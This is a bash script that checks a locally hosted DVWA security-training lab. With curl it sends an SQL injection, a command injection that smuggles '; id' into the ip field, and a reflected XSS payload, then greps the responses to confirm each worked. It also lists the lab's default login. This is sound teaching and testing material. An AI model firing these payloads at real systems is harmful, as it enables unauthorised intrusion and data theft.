#!/usr/bin/env bash
# Localhost-only verification checklist for DVWA (requires port-forward on :8080
# and manual login session cookie PHPSESSID copied from your browser after setup.php).
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:8080}"
echo "Checking DVWA reachability at ${BASE_URL} ..."
curl -sS -o /dev/null -w "HTTP %{http_code} on /login.php\n" "${BASE_URL}/login.php"

if [[ -z "${PHPSESSID:-}" ]]; then
  echo ""
  echo "To test authenticated vulnerabilities from CLI, log in at ${BASE_URL}/login.php"
  echo "(admin / password), run setup.php -> Create/Reset Database, set Security Level -> low,"
  echo "then export PHPSESSID=<your-cookie> and re-run this script."
  exit 0
fi

COOKIE="PHPSESSID=${PHPSESSID}; security=low"

echo ""
echo "=== 1. SQL Injection (' OR '1'='1) ==="
curl -sS -G "${BASE_URL}/vulnerabilities/sqli/"   -H "Cookie: ${COOKIE}"   --data-urlencode "id=' OR '1'='1"   --data-urlencode "Submit=Submit" | grep -oE "First name:[^<]+" | head -n 5

echo ""
echo "=== 2. Command Injection (127.0.0.1; id) ==="
curl -sS -X POST "${BASE_URL}/vulnerabilities/exec/"   -H "Cookie: ${COOKIE}"   --data-urlencode "ip=127.0.0.1; id"   --data-urlencode "Submit=Submit" | grep -E "uid=|ping" | head -n 5

echo ""
echo "=== 3. Reflected XSS (<script>alert('XSS')</script>) ==="
curl -sS -G "${BASE_URL}/vulnerabilities/xss_r/"   -H "Cookie: ${COOKIE}"   --data-urlencode "name=<script>alert('XSS')</script>" | grep -o "<script>alert('XSS')</script>"
